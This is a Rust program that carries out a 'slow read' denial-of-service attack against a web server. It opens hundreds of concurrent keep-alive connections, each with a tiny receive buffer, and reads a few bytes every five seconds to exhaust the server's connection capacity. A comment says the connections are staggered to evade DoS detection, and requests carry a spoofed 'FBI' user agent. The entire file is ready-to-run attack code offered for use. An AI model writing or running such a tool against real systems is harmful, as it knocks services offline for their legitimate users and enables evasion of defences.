use socket2::{Socket, Domain, Type, Protocol};
use std::env;
use std::net::{SocketAddr, ToSocketAddrs};
use std::sync::Arc;
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use tokio::time::sleep;

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error>> {
    let args: Vec<String> = env::args().collect();
    if args.len() < 4 {
        eprintln!("Usage: cargo run -- <Target_Host:Port> <Path> <Max_Connections>");
        eprintln!("Example: cargo run -- 1.2.3.4:80 /download.zip 500");
        std::process::exit(1);
    }

    let target = &args[1];
    let path = Arc::new(args[2].clone());
    let max_conns: usize = args[3].parse().expect("Max_Connections must be a number");

    // name resolve
    let addr = target.to_socket_addrs()?.next().ok_or("Failed to resolve address")?;

    println!("Target: {}, Path: {}, Max Connections: {}", addr, path, max_conns);

    let mut handles = vec![];

    for i in 0..max_conns {
        let path_clone = Arc::clone(&path);
        
        // invoke connection as asynchronous 
        let handle = tokio::spawn(async move {
            if let Err(e) = run_slow_read(addr, &path_clone, i).await {
                eprintln!("Connection {} error: {}", i, e);
            }
        });
        handles.push(handle);
        
        // include delay for
        // evate to server side Dos detection and struct the connection
        
        sleep(Duration::from_millis(10)).await;
    }

   
    // wait all task
    for handle in handles {
        let _ = handle.await;
    }

    Ok(())
}

/*
async fn run_slow_read(addr: SocketAddr, path: &str, id: usize) -> Result<(), Box<dyn std::error::Error>> {
    let socket = Socket::new(Domain::for_address(addr), Type::STREAM, Some(Protocol::TCP))?;
    
    
    socket.set_recv_buffer_size(512)?;
    socket.set_nonblocking(true)?;

    let mut stream = TcpStream::connect_std(socket.into(), &addr).await?;
    
    let request = format!(
        "GET {} HTTP/1.1\r\nHost: {}\r\nConnection: keep-alive\r\n\r\n",
        path, addr.ip()
    );
    stream.write_all(request.as_bytes()).await?;

    let mut buffer = vec![0u8; 32];
    loop {
        match stream.read(&mut buffer).await {
            Ok(0) => break,
            Ok(n) => {
                // something wrong 
                if id % 100 == 0 {
                    println!("[Conn {}] Read {} bytes, sleeping...", id, n);
                }
                sleep(Duration::from_secs(5)).await;
            }
            Err(_) => break,
        }
    }
    Ok(())
}
*/


async fn run_slow_read(addr: SocketAddr, path: &str, id: usize) -> Result<(), Box<dyn std::error::Error>> {
    // 1. socket2 
    let socket = Socket::new(Domain::for_address(addr), Type::STREAM, Some(Protocol::TCP))?;
    
    // 2. minimalize recv buffer (for Slow Read)
    socket.set_recv_buffer_size(512)?;
    
    // 3. unblocking mode（for Tokio）
    socket.set_nonblocking(true)?;

    // 4. connection
    // to std TcpStream 
    let _ = socket.connect(&addr.into()); 

    // 5. socket2 to std::net::TcpStream 
    let std_stream: std::net::TcpStream = socket.into();

    // 6. std to tokio TcpStream 
    let mut stream = TcpStream::from_std(std_stream)?;
    
    // HTTP request 
    let request = format!(
        "GET {} HTTP/1.1\r\nHost: {}\r\nConnection: keep-alive\r\nUser-Agent: FBI\r\n\r\n",
        path, addr.ip()
    );
    stream.write_all(request.as_bytes()).await?;

    let mut buffer = vec![0u8; 32];
    loop {
        // read().await tokio asynchronous
        match stream.read(&mut buffer).await {
            Ok(0) => break,
            Ok(n) => {
                if id % 100 == 0 {
                    println!("[Conn {}] Read {} bytes, holding...", id, n);
                }
                sleep(Duration::from_secs(5)).await;
            }
            Err(_) => break,
        }
    }
    Ok(())
}

